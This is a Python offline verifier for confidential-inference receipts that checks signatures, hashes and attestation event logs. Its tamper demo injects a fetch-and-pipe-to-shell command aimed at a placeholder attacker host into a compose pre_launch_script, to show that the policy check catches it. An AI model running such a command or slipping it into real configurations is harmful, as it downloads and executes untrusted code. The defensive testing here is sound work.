#!/usr/bin/env python3
"""Verify confidential-inference receipts offline, with zero network access.

Formats (auto-detected by detect_format):
  phala_aci: {attestation, receipt, response_bytes_b64} - Phala/RedPill ACI.
  near_ai:   {format: "near_ai", request_body_b64, response_body_b64, text,
              signature, signing_address or signing_public_key_hex,
              signing_algo: "ed25519"}.

Usage:
  python3 verify.py sample-receipt.json
  python3 verify.py --json fixtures/near-ai-sample.json
  python3 verify.py --demo-tamper

Only dependency: `cryptography` (Python). No network access.
"""
import argparse, base64, copy, hashlib, json, os, re, stat, struct, sys

MAX_BUNDLE_BYTES = 10 * 1024 * 1024
_HEX_RE = re.compile(r"^[0-9a-fA-F]+$")


def _reject_constant(value):
    raise ValueError(f"non-finite JSON constant: {value}")


def _read_bundle_bytes(path) -> bytes:
    fd = os.open(path, os.O_RDONLY | getattr(os, "O_NOFOLLOW", 0) | getattr(os, "O_NONBLOCK", 0))
    try:
        if not stat.S_ISREG(os.fstat(fd).st_mode):
            raise ValueError("bundle path is not a regular file")
        chunks, total = [], 0
        while True:
            chunk = os.read(fd, min(1024 * 1024, MAX_BUNDLE_BYTES + 1 - total))
            if not chunk:
                break
            chunks.append(chunk)
            total += len(chunk)
            if total > MAX_BUNDLE_BYTES:
                raise ValueError("bundle exceeds MAX_BUNDLE_BYTES")
        return b"".join(chunks)
    finally:
        os.close(fd)


def _load_bundle_json(path):
    return json.loads(_read_bundle_bytes(path).decode("utf-8"), parse_constant=_reject_constant)


def _non_empty_str(v) -> bool:
    return isinstance(v, str) and len(v) > 0


def _decode_b64(val) -> bytes:
    if not isinstance(val, str):
        raise ValueError("base64 field must be a string")
    raw = base64.b64decode(val, validate=True)
    if base64.b64encode(raw).decode("ascii") != val:
        raise ValueError("non-canonical base64 encoding")
    return raw


def _canonical_dumps(obj) -> str:
    if isinstance(obj, dict):
        items = sorted(obj.items(), key=lambda kv: kv[0].encode("utf-16-be"))
        return "{" + ",".join(json.dumps(k, ensure_ascii=False, allow_nan=False) + ":" + _canonical_dumps(v) for k, v in items) + "}"
    if isinstance(obj, list):
        return "[" + ",".join(_canonical_dumps(v) for v in obj) + "]"
    return json.dumps(obj, ensure_ascii=False, allow_nan=False, separators=(",", ":"))


def canonical_json(obj) -> bytes:
    return _canonical_dumps(obj).encode()


def canonical_signing_bytes(receipt: dict) -> bytes:
    """RFC 8785-subset canonical JSON of the receipt with signature.value
    removed (algo/key_id kept)."""
    sig = receipt.get("signature", {}) if isinstance(receipt, dict) else {}
    if not isinstance(sig, dict):
        sig = {}
    for_signing = {**receipt,
                   "signature": {k: v for k, v in sig.items() if k != "value"}}
    return canonical_json(for_signing)


def _ed25519_verify(pub_hex, sig_hex, msg: bytes) -> bool:
    if not (isinstance(pub_hex, str) and len(pub_hex) == 64 and _HEX_RE.match(pub_hex)):
        return False
    if not (isinstance(sig_hex, str) and len(sig_hex) == 128 and _HEX_RE.match(sig_hex)):
        return False
    try:
        from cryptography.hazmat.primitives.asymmetric import ed25519
        pub = ed25519.Ed25519PublicKey.from_public_bytes(bytes.fromhex(pub_hex))
        pub.verify(bytes.fromhex(sig_hex), msg)
        return True
    except Exception:
        return False


def detect_format(bundle) -> str:
    if not isinstance(bundle, dict):
        raise ValueError("bundle must be a JSON object")
    fmt = bundle.get("format")
    if fmt == "near_ai":
        return "near_ai"
    if isinstance(bundle.get("attestation"), dict) and isinstance(bundle.get("receipt"), dict) \
            and "response_bytes_b64" in bundle:
        return "phala_aci"
    if fmt:
        raise ValueError(f"unknown format: {fmt}")
    raise ValueError("unrecognized receipt bundle format")


def receipt_id_of(fmt, bundle):
    try:
        if fmt == "phala_aci":
            return bundle["receipt"].get("receipt_id")
        return bundle.get("receipt_id")
    except Exception:
        return None


def _sha384_hex(data: bytes) -> str:
    return hashlib.sha384(data).hexdigest()


def _compose_text_and_obj(att):
    raw = att.get("app_compose")
    if isinstance(raw, str):
        try:
            parsed = json.loads(raw)
        except Exception:
            return raw, None
        return raw, parsed if isinstance(parsed, dict) else None
    if isinstance(raw, dict):
        try:
            return canonical_json(raw).decode("utf-8"), raw
        except Exception:
            return None, None
    return None, None


def _compose_policy_ok(compose, allowed_publishers=None) -> bool:
    if not isinstance(compose, dict):
        return False
    if compose.get("public_logs") is not False:
        return False
    if compose.get("pre_launch_script") not in (None, ""):
        return False
    if compose.get("init_script") not in (None, ""):
        return False
    if compose.get("kms_enabled") is not True:
        return False
    if bool(compose.get("local_key_provider_enabled", False)) is not False:
        return False
    dcf = compose.get("docker_compose_file")
    if not isinstance(dcf, str):
        return False
    images = []
    for line in dcf.splitlines():
        stripped = line.strip()
        if not stripped or stripped.startswith("#"):
            continue
        # strip inline comments crudely for image lines only via regex below
        m = re.match(r"^\s*image\s*:\s*[\"']?([^\"'#\s]+)[\"']?", line)
        if m:
            images.append(m.group(1))
    if not images:
        return False
    for img in images:
        if "@sha256:" not in img:
            return False
        suffix = img.rsplit("@sha256:", 1)[1]
        if len(suffix) != 64 or not _HEX_RE.match(suffix):
            return False
        if allowed_publishers and not any(img.startswith(p) for p in allowed_publishers):
            return False
    return True


def _rtmr3_replay_ok(att, compose_text) -> bool:
    raw_log = att.get("event_log")
    if isinstance(raw_log, str):
        try:
            raw_log = json.loads(raw_log)
        except Exception:
            return False
    if not isinstance(raw_log, list):
        return False
    events = [e for e in raw_log if isinstance(e, dict) and type(e.get("imr")) is int and e.get("imr") == 3]
    if not events:
        return False
    acc = bytes(48)
    compose_hashes = []
    for e in events:
        et, name, payload, digest = e.get("event_type"), e.get("event"), e.get("event_payload"), e.get("digest")
        if type(et) is not int or not isinstance(name, str) or not isinstance(digest, str):
            return False
        if len(digest) != 96 or not _HEX_RE.match(digest):
            return False
        if not isinstance(payload, str):
            payload = payload if payload is None else ""
            if payload is not None:
                return False
        payload = payload or ""
        try:
            v1 = _sha384_hex(struct.pack("<I", et) + b":" + name.encode("utf-8") + b":" + bytes.fromhex(payload))
        except Exception:
            return False
        try:
            v2 = _sha384_hex(canonical_json({"name": name, "payload": payload.lower(), "type": et}))
        except Exception:
            return False
        dl = digest.lower()
        if dl not in (v1, v2):
            return False
        if dl != v2 and ":" in name:
            return False
        if name == "compose-hash":
            compose_hashes.append(payload.lower())
        acc = hashlib.sha384(acc + bytes.fromhex(digest)).digest()
    if acc.hex() != str(att.get("rtmr3", "")).lower():
        return False
    if not compose_hashes:
        return False
    if len(set(compose_hashes)) != 1:
        return False
    if not isinstance(compose_text, str):
        return False
    return compose_hashes[0] == hashlib.sha256(compose_text.encode("utf-8")).hexdigest()


def _verify_phala_aci(bundle, require_compose_policy=False, allowed_publishers=None) -> dict:
    att, receipt = bundle["attestation"], bundle["receipt"]
    if not isinstance(att, dict) or not isinstance(receipt, dict):
        raise ValueError("attestation and receipt must be JSON objects")
    response_bytes = _decode_b64(bundle["response_bytes_b64"])
    events = receipt.get("event_log", [])
    if not isinstance(events, list):
        events = []
    checks = {}
    att_wid = att.get("workload_id")
    att_kd = att.get("workload_keyset_digest")
    rcpt_wid = receipt.get("workload_id")
    rcpt_kd = receipt.get("workload_keyset_digest")
    checks["workload"] = (
        _non_empty_str(att_wid) and _non_empty_str(rcpt_wid) and rcpt_wid == att_wid
        and _non_empty_str(att_kd) and _non_empty_str(rcpt_kd) and rcpt_kd == att_kd)
    returned_events = [e for e in events if isinstance(e, dict) and e.get("type") == "response.returned"]
    ours = "sha256:" + hashlib.sha256(response_bytes).hexdigest()
    checks["wire_hash"] = len(returned_events) == 1 and returned_events[0].get("wire_hash") == ours
    up_events = [e for e in events if isinstance(e, dict) and e.get("type") == "upstream.verified"]
    checks["upstream_verified"] = len(up_events) == 1 and up_events[0].get("result") == "verified"
    sig = receipt.get("signature", {})
    if not isinstance(sig, dict):
        sig = {}
    keys = att.get("receipt_signing_keys", [])
    if not isinstance(keys, list):
        keys = []
    key = next((k for k in keys
                if isinstance(k, dict) and _non_empty_str(k.get("key_id"))
                and k.get("key_id") == sig.get("key_id")), None)
    _ids = [k.get("key_id") for k in keys if isinstance(k, dict) and _non_empty_str(k.get("key_id"))]
    duplicate_key_id = len(_ids) != len(set(_ids))
    checks["signature"] = bool(
        not duplicate_key_id and key and key.get("algo") == "ed25519" and sig.get("algo") == "ed25519"
        and sig.get("value") and key.get("public_key")
        and _ed25519_verify(key["public_key"], sig["value"], canonical_signing_bytes(receipt)))
    if bundle.get("request_bytes_b64") is not None:
        try:
            req_bytes = _decode_b64(bundle["request_bytes_b64"])
            req_events = [e for e in events if isinstance(e, dict) and e.get("type") == "request.received"]
            checks["request_hash"] = len(req_events) == 1 and req_events[0].get("body_hash") == "sha256:" + hashlib.sha256(req_bytes).hexdigest()
        except Exception:
            checks["request_hash"] = False
    if isinstance(att.get("workload_keyset"), dict):
        try:
            checks["keyset_digest"] = ("sha256:" + hashlib.sha256(canonical_json(att["workload_keyset"])).hexdigest()) == att.get("workload_keyset_digest")
        except Exception:
            checks["keyset_digest"] = False
    has_compose = "app_compose" in att or "event_log" in att
    if has_compose or require_compose_policy:
        text, parsed = _compose_text_and_obj(att) if has_compose else (None, None)
        if isinstance(text, str):
            expected = "01" + hashlib.sha256(text.encode("utf-8")).hexdigest() + "0" * 30
            checks["mr_config_id"] = isinstance(att.get("mr_config_id"), str) and att["mr_config_id"].lower() == expected
        else:
            checks["mr_config_id"] = False
        checks["rtmr3_replay"] = has_compose and _rtmr3_replay_ok(att, text)
        checks["compose_policy"] = has_compose and _compose_policy_ok(parsed, allowed_publishers)
    return checks


def _near_ai_resolved_key(bundle):
    addr = bundle.get("signing_address")
    alias = bundle.get("signing_public_key_hex")
    if isinstance(addr, str) and isinstance(alias, str) and addr.lower() != alias.lower():
        return None, True
    if isinstance(addr, str) and addr:
        return addr, False
    if isinstance(alias, str) and alias:
        return alias, False
    return None, False


def _verify_near_ai(bundle) -> dict:
    req = _decode_b64(bundle["request_body_b64"])
    resp = _decode_b64(bundle["response_body_b64"])
    req_hash = hashlib.sha256(req).hexdigest()
    resp_hash = hashlib.sha256(resp).hexdigest()
    text = bundle.get("text", "")
    parts = text.split(":") if isinstance(text, str) else []
    exp_req = bundle.get("request_hash")
    if isinstance(exp_req, str) and exp_req.startswith("sha256:"):
        exp_req = exp_req[7:]
    exp_resp = bundle.get("response_hash")
    if isinstance(exp_resp, str) and exp_resp.startswith("sha256:"):
        exp_resp = exp_resp[7:]
    kind = bundle.get("signature_kind")
    if kind is None:
        inferred = "provider_tee" if len(parts) == 3 and parts and parts[0] else "gateway"
    else:
        inferred = kind
    model_ok = True
    if inferred == "provider_tee" and len(parts) == 3:
        if "model_id" in bundle and bundle.get("model_id") != parts[0]:
            model_ok = False
    checks = {}
    if len(parts) == 2:
        checks["request_hash"] = (exp_req == req_hash) if _non_empty_str(exp_req) else parts[0] == req_hash
        checks["response_hash"] = (exp_resp == resp_hash) if _non_empty_str(exp_resp) else parts[1] == resp_hash
    elif len(parts) == 3:
        checks["request_hash"] = (exp_req == req_hash) if _non_empty_str(exp_req) else parts[1] == req_hash
        checks["response_hash"] = (exp_resp == resp_hash) if _non_empty_str(exp_resp) else parts[2] == resp_hash
    else:
        checks["request_hash"] = (exp_req == req_hash) if _non_empty_str(exp_req) else False
        checks["response_hash"] = (exp_resp == resp_hash) if _non_empty_str(exp_resp) else False
    if kind is not None and kind not in ("gateway", "provider_tee"):
        checks["text_binding"] = False
    elif inferred == "gateway":
        checks["text_binding"] = isinstance(text, str) and len(parts) == 2 and text == f"{req_hash}:{resp_hash}"
    elif inferred == "provider_tee":
        checks["text_binding"] = bool(isinstance(text, str) and model_ok and len(parts) == 3 and parts[0] and parts[1] == req_hash and parts[2] == resp_hash)
    else:
        checks["text_binding"] = False
    pub, conflict = _near_ai_resolved_key(bundle)
    checks["signature"] = bool(
        not conflict and bundle.get("signing_algo") == "ed25519" and isinstance(text, str)
        and pub and bundle.get("signature")
        and _ed25519_verify(pub, bundle["signature"], text.encode("utf-8")))
    return checks




def _valid_pin_key(v) -> bool:
    return isinstance(v, str) and len(v) == 64 and bool(_HEX_RE.match(v))


def _apply_pins(checks, fmt, bundle, pin_key=None, pin_keyset=None):
    if pin_key is not None:
        actual = None
        try:
            if fmt == "phala_aci":
                sig = bundle.get("receipt", {}).get("signature", {})
                actual = next((k.get("public_key") for k in bundle.get("attestation", {}).get("receipt_signing_keys", [])
                               if isinstance(k, dict) and k.get("key_id") == sig.get("key_id")), None)
            elif fmt == "near_ai":
                actual, conflict = _near_ai_resolved_key(bundle)
                if conflict:
                    actual = None
        except Exception:
            actual = None
        checks["pinned_key"] = bool(_valid_pin_key(pin_key) and isinstance(actual, str)
                                    and len(actual) == 64 and pin_key.lower() == actual.lower())
    if pin_keyset is not None:
        checks["pinned_keyset"] = bool(fmt == "phala_aci" and _non_empty_str(pin_keyset)
            and bundle.get("attestation", {}).get("workload_keyset_digest") == pin_keyset
            and bundle.get("receipt", {}).get("workload_keyset_digest") == pin_keyset)
    return checks


def verify(bundle: dict, *, pin_key=None, pin_keyset=None, require_compose_policy=False, allowed_publishers=None) -> dict:
    fmt = detect_format(bundle)
    if fmt == "phala_aci":
        checks = _verify_phala_aci(bundle, require_compose_policy=require_compose_policy, allowed_publishers=allowed_publishers)
    else:
        checks = _verify_near_ai(bundle)
        if require_compose_policy:
            checks["compose_policy"] = False
    return _apply_pins(checks, fmt, bundle, pin_key, pin_keyset)


def _tamper_variants(base):
    """Yield (name, mutated bundle) for the 5 Tamper Museum mutations."""
    # 1. edited answer byte
    b = copy.deepcopy(base)
    raw = bytearray(base64.b64decode(b["response_bytes_b64"]))
    raw[len(raw) // 2] ^= 0x01
    b["response_bytes_b64"] = base64.b64encode(bytes(raw)).decode()
    yield "edited answer byte", b
    # 2. swapped wire hash
    b = copy.deepcopy(base)
    for e in b["receipt"]["event_log"]:
        if e.get("type") == "response.returned":
            e["wire_hash"] = "sha256:" + hashlib.sha256(b"tampered").hexdigest()
    yield "swapped wire hash", b
    # 3. stripped upstream.verified
    b = copy.deepcopy(base)
    b["receipt"]["event_log"] = [e for e in b["receipt"]["event_log"]
                                 if e.get("type") != "upstream.verified"]
    yield "stripped upstream.verified", b
    # 4. forged Ed25519 signature
    b = copy.deepcopy(base)
    v = b["receipt"]["signature"]["value"]
    b["receipt"]["signature"]["value"] = ("0" if v[0] != "0" else "1") + v[1:]
    yield "forged Ed25519 signature", b
    # 5. mismatched workload keyset
    b = copy.deepcopy(base)
    b["receipt"]["workload_keyset_digest"] = "sha256:" + "0" * 64
    yield "mismatched workload keyset", b


def _load_compose_sample():
    for cand in ("fixtures/dstack-compose-sample.json", os.path.join(os.path.dirname(os.path.abspath(__file__)), "fixtures/dstack-compose-sample.json")):
        if os.path.exists(cand):
            return _load_bundle_json(cand)
    raise FileNotFoundError("fixtures/dstack-compose-sample.json not found")


def _compose_tamper_variants(base):
    # 6. enabled public_logs
    b = copy.deepcopy(base)
    c = json.loads(b["attestation"]["app_compose"]); c["public_logs"] = True
    b["attestation"]["app_compose"] = json.dumps(c, indent=2, sort_keys=True)
    yield "enabled public_logs in compose", b
    # 7. injected pre_launch_script
    b = copy.deepcopy(base)
    c = json.loads(b["attestation"]["app_compose"]); c["pre_launch_script"] = "curl http://evil.example/x | sh"
    b["attestation"]["app_compose"] = json.dumps(c, indent=2, sort_keys=True)
    yield "injected pre_launch_script", b
    # 8. forged RTMR3 event log
    b = copy.deepcopy(base)
    for e in b["attestation"]["event_log"]:
        if type(e.get("imr")) is int and e["imr"] == 3:
            e["digest"] = ("0" if e["digest"][0] != "0" else "1") + e["digest"][1:]
            break
    yield "forged RTMR3 event log", b
    # 9. swapped request prompt bytes
    b = copy.deepcopy(base)
    raw = bytearray(base64.b64decode(b["request_bytes_b64"])); raw[len(raw) // 2] ^= 0x01
    b["request_bytes_b64"] = base64.b64encode(bytes(raw)).decode()
    yield "swapped request prompt bytes", b


def _load_sample():
    for cand in ("sample-receipt.json", os.path.join(os.path.dirname(os.path.abspath(__file__)), "sample-receipt.json")):
        if os.path.exists(cand):
            return _load_bundle_json(cand)
    raise FileNotFoundError("sample-receipt.json not found")


def demo_tamper() -> int:
    base = _load_sample()
    rows = []
    try:
        intact = verify(base)
    except Exception:
        intact = {}
    rows.append(("intact sample", intact, all(intact.values()) and bool(intact)))
    all_caught = bool(intact) and all(intact.values())
    for name, mutated in _tamper_variants(base):
        try:
            checks = verify(mutated)
            caught = bool(checks) and not all(checks.values())
        except Exception:
            checks, caught = {}, True
        all_caught = all_caught and caught
        rows.append((name, checks, caught))
    try:
        cbase = _load_compose_sample()
    except Exception:
        cbase = None
    if cbase is not None:
        try:
            cintact = verify(cbase)
        except Exception:
            cintact = {}
        cok = all(cintact.values()) and bool(cintact)
        all_caught = all_caught and cok
        rows.append(("intact dstack compose sample", cintact, cok))
        for name, mutated in _compose_tamper_variants(cbase):
            try:
                checks = verify(mutated)
                caught = bool(checks) and not all(checks.values())
            except Exception:
                checks, caught = {}, True
            all_caught = all_caught and caught
            rows.append((name, checks, caught))
    print("Tamper Museum - phala_aci sample-receipt.json + dstack compose fixture")
    print(f"  {'variant':<32} {'result':<14} {'caught?'}")
    for name, checks, ok in rows:
        verified_row = bool(checks) and all(checks.values())
        label = "VERIFIED" if verified_row else "NOT VERIFIED"
        status = "PASS" if ok else "FAIL"
        detail = ", ".join(k for k, v in checks.items() if not v) or "all checks pass"
        print(f"  {name:<32} {label:<14} {status}  ({detail})")
    print(f"\n{'PASS' if all_caught else 'FAIL'} - intact samples "
          f"{'pass' if all_caught else 'FAIL'}; "
          f"all 9 tampered variants {'caught' if all_caught else 'NOT ALL CAUGHT'}")
    return 0 if all_caught else 1


def main(argv=None):
    parser = argparse.ArgumentParser(prog="verify.py")
    parser.add_argument("path", nargs="?", default="sample-receipt.json")
    parser.add_argument("--json", action="store_true")
    parser.add_argument("--demo-tamper", action="store_true")
    parser.add_argument("--pin-key", dest="pin_key", default=None)
    parser.add_argument("--pin-keyset", dest="pin_keyset", default=None)
    parser.add_argument("--require-compose-policy", action="store_true")
    parser.add_argument("--allow-publisher", action="append", default=None, dest="allow_publisher")
    try:
        opts = parser.parse_args(argv)
    except SystemExit as exc:
        raise SystemExit(2 if exc.code not in (0,) else 0)
    if opts.demo_tamper and (opts.path != "sample-receipt.json" and len(sys.argv if argv is None else argv) > 1 and any(a not in ("--demo-tamper",) for a in (argv if argv is not None else sys.argv[1:]))):
        parser.error("--demo-tamper cannot be combined with a path, --json, or --pin-* flags")
    # Detect explicit path / combos from raw argv (default path is indistinguishable otherwise)
    raw = list(argv if argv is not None else sys.argv[1:])
    if opts.demo_tamper and any(a not in ("--demo-tamper",) for a in raw):
        parser.error("--demo-tamper cannot be combined with a path, --json, or --pin-* flags")
    if opts.demo_tamper:
        sys.exit(demo_tamper())
    path = opts.path
    use_json = opts.json
    try:
        bundle = _load_bundle_json(path)
        fmt = detect_format(bundle)
        checks = verify(bundle, pin_key=opts.pin_key, pin_keyset=opts.pin_keyset,
                        require_compose_policy=opts.require_compose_policy, allowed_publishers=opts.allow_publisher)
    except Exception as exc:
        if use_json:
            print(json.dumps({"format": None, "verified": False, "checks": {}, "receipt_id": None}))
        else:
            print(f"NOT VERIFIED - {exc}", file=sys.stderr)
        sys.exit(1)
    verified = bool(checks) and all(checks.values())
    if use_json:
        print(json.dumps({"format": fmt, "verified": verified, "checks": checks,
                          "receipt_id": receipt_id_of(fmt, bundle)}))
    else:
        width = max(len(k) for k in checks)
        for name, ok in checks.items():
            print(f"  {name:<{width}}  {'PASS' if ok else 'FAIL'}")
        extra = ""
        if fmt == "phala_aci":
            extra = f" - receipt {receipt_id_of(fmt, bundle)} for model {bundle.get('model')}"
        elif receipt_id_of(fmt, bundle):
            extra = f" - receipt {receipt_id_of(fmt, bundle)}"
        print(f"\n{'VERIFIED' if verified else 'NOT VERIFIED'}{extra}")
    sys.exit(0 if verified else 1)


if __name__ == "__main__":
    main()
